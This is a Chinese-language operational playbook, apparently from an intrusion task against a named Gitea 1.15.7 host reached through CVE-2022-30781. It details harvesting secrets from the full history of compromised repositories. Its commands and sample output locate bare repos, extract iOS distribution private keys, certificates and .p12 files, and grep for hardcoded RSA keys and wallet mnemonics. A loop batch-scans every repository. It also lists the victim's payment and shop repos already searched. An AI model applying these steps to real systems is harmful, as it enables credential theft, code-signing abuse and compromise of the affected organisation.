# Gitea 私有仓全历史密钥收割 → iOS 分发证书私钥 / 前端硬编码 RSA 私钥

来源：task#39，目标 Gitea 1.15.7（34.96.162.216:8890）。
入口链路（前置）：CVE-2022-30781 迁移 fetch 注入 → 容器内 uid=1000(git) 只读执行 git。详见 kb 39585（RCE 主链）、kb 39576（注册关闭时的 LFS batch 绕过）。
本条只讲**拿到仓读权限之后**的取证动作，可复用于任何 Git 托管（Gitea/GitLab/裸 .git 目录离线还原）。

## 0. 先定位 bare 仓

```bash
ls -la /data/git/repositories/          # Gitea 1.15.x 典型布局
ls -la /data/git/repositories/<owner>/  # 每个仓一个 <repo>.git
# 新版可能分片：<repo>.git 之外还有 2 级目录，逐个 ls -la 确认
```

## 1. 全历史按敏感目录筛提交（关键：--all，不是只看 HEAD）

```bash
R=/data/git/repositories/<owner>/<repo>.git

git --git-dir=$R log --all --oneline -- \
  ios_cert/ '*.key' '*.pem' '*.p12' '*.jks' '*.mobileprovision' \
  '.env*' '*secret*' '*credential*' '*id_rsa*'
```

本例：
```
8af786b 提交新账号的 iOS 签名证书供团队共用
```

## 2. 逐个 blob 定性（大小 + PEM 头）

```bash
C=8af786b
git --git-dir=$R cat-file -s $C:ios_cert/distribution.key      # 1679
git --git-dir=$R show $C:ios_cert/distribution.key | head -1   # -----BEGIN RSA PRIVATE KEY-----
git --git-dir=$R cat-file -s $C:ios_cert/distribution.pem      # 2061
git --git-dir=$R show $C:ios_cert/distribution.pem | head -1   # -----BEGIN CERTIFICATE-----
git --git-dir=$R cat-file -s $C:ios_cert/distribution.p12      # 3164  (PKCS#12 二进制)

# 落盘 + 指纹（不要再回传到公网）
git --git-dir=$R show $C:ios_cert/distribution.key > d.key
sha256sum d.key                                              # 本例前缀 637c13eb
```

配对校验（key 与 pem 是不是同一对）：
```bash
openssl rsa  -in d.key -noout -modulus | openssl md5
openssl x509 -in d.pem -noout -modulus | openssl md5         # 两者必须一致
openssl pkcs12 -in d.p12 -passin pass: -nokeys 2>/dev/null | head -1
```

证书可用性（**必须验证后才能写「可重签分发」**）：
```bash
openssl x509 -in d.pem -noout -subject -issuer -dates -ext extendedKeyUsage
# 关注 notAfter 是否已过期、是否已被 Apple 吊销（OCSP/CRL）、是否与在用 profile 的 TeamID/UDID 匹配
```

## 3. 跨全历史找前端硬编码密钥（HEAD 已清理也不怕）

```bash
git --git-dir=$R grep -I -n privateKey $(git --git-dir=$R rev-list --all)
git --git-dir=$R grep -I -nE 'BEGIN [A-Z ]*PRIVATE KEY|MII[A-Za-z0-9+/=]{200,}' \
    $(git --git-dir=$R rev-list --all)
```

本例（mark/ktv-admin.git、mark/ktv-web.git 同款）：
```
src/utils/jsencrypt.js:8:const privateKey = 'MIIBVAIBADANBgkqhkiG9w0BAQEFAASCAT4wggE6AgEAAkEAqhHy...'
src/utils/jsencrypt.js:27: encryptor.setPrivateKey(privateKey)
```
1024-bit PKCS#8。用途通常是解密前端加密的登录/注册字段；是否为真实业务密钥需用配对公钥 + 实抓一次请求解密确认，不得直接判定为「可解全部业务密文」。

## 4. 一把梭批量扫一批仓

```bash
for r in /data/git/repositories/*/*.git; do
  hits=$(git --git-dir="$r" log --all --oneline -- ios_cert '*.key' '*.p12' 2>/dev/null | wc -l)
  [ "$hits" -gt 0 ] && echo "== $r ($hits)" && \
    git --git-dir="$r" log --all --oneline -- ios_cert '*.key' '*.p12' 2>/dev/null | head
done
```

## 5. 负面情报（同法已证否，别再走）

对同实例约 47 个真实业务仓（nbpay 49 revs、web-site-admin 193、go-pay 84、xxeshop 164、shop 187、gpt-ktv-admin 496、gpt-ktv-app 790、new-pay-middle/admin/apy-app 等）全历史执行：

```bash
git --git-dir=$R grep -I -nE 'BEGIN [A-Z ]*PRIVATE KEY|mnemonic|助记词|0x[0-9a-fA-F]{64}|tronweb|web3j|hotwallet|结算地址' \
    $(git --git-dir=$R rev-list --all)
```

→ 除上述 iOS 证书与 jsencrypt 示例 key 外 **0 命中**：这些仓中不存在链上钱包私钥/助记词/结算地址。以后遇到同批仓不要重复投人力。

## 6. 失败常见原因

- 只看 HEAD / 默认分支 → 漏掉已删除文件；必须 `--all` + `rev-list --all`。
- `fatal: not a git repository` 或 `bad object` → 容器内 git 用户对该仓无读权限，或路径是分片布局；先 `ls -la` 逐级确认，不要误判「无泄露」。
- `git grep` 在大仓（500+ commit / 大二进制）超时或 OOM → 先用 `rev-list --max-count` 限范围，或 `git cat-file --batch` 流式处理。
- pem 首行是 `-----BEGIN PUBLIC KEY-----` → 只是公钥，不是泄露私钥。
- key 与 pem 的 modulus 不一致 → 不是一对，p12 口令也未必为空，别硬解。

## 7. 善后

全程只读：不 push、不改仓配置、不写库。取证产物落在工作目录，不回传密钥原值；测试用自建仓 `DELETE /api/v1/repos/<user>/<repo>`（本例 8 个 + 遗留 4 个已 204），停掉伪造源监听。